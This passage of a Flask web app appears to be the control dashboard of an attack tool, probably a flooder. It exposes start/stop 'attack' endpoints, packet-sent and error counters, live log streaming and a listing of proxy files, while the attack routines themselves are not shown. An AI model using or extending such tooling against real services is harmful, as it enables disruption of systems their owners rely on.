                `<div class="log-entry log-${log.level}">[${log.time}] ${log.msg}</div>`
            ).join('');
            container.scrollTop = container.scrollHeight;
        }
        
        function startUptime() {
            uptimeInterval = setInterval(() => {
                if (!startTime) return;
                const diff = Math.floor((Date.now() - startTime) / 1000);
                const h = String(Math.floor(diff / 3600)).padStart(2, '0');
                const m = String(Math.floor((diff % 3600) / 60)).padStart(2, '0');
                const s = String(diff % 60).padStart(2, '0');
                document.getElementById('stat-uptime').textContent = `${h}:${m}:${s}`;
            }, 1000);
        }
        
        function stopUptime() {
            if (uptimeInterval) clearInterval(uptimeInterval);
            document.getElementById('stat-uptime').textContent = '00:00:00';
        }
        
        // Poll stats
        setInterval(() => {
            fetch('/api/stats')
                .then(res => res.json())
                .then(data => {
                    document.getElementById('stat-sent').textContent = data.sent.toLocaleString();
                    document.getElementById('stat-errors').textContent = data.errors.toLocaleString();
                });
        }, 1000);
        
        // Initial UI
        updateModeUI('1');
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML_TEMPLATE)

@app.route('/api/start', methods=['POST'])
def api_start():
    config = request.get_json()
    success, message = start_attack(config)
    return jsonify({"success": success, "message": message})

@app.route('/api/stop', methods=['POST'])
def api_stop():
    success, message = stop_attack()
    return jsonify({"success": success, "message": message})

@app.route('/api/stats')
def api_stats():
    return jsonify(attack_state["stats"])

@app.route('/api/logs')
def api_logs():
    def event_stream():
        last_len = 0
        while attack_state["running"]:
            with attack_state["log_lock"]:
                logs = attack_state["logs"]
                if len(logs) > last_len:
                    new_logs = logs[last_len:]
                    last_len = len(logs)
                    yield f"data: {json.dumps(new_logs)}\n\n"
            time.sleep(0.5)
        # Send final logs
        with attack_state["log_lock"]:
            yield f"data: {json.dumps(attack_state['logs'])}\n\n"
    
    return Response(stream_with_context(event_stream()), mimetype='text/event-stream')

@app.route('/api/proxy-files')
def api_proxy_files():
    files = []
    for f in glob.glob("*.txt"):
        files.append(f)
    return jsonify(files)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port, threaded=True)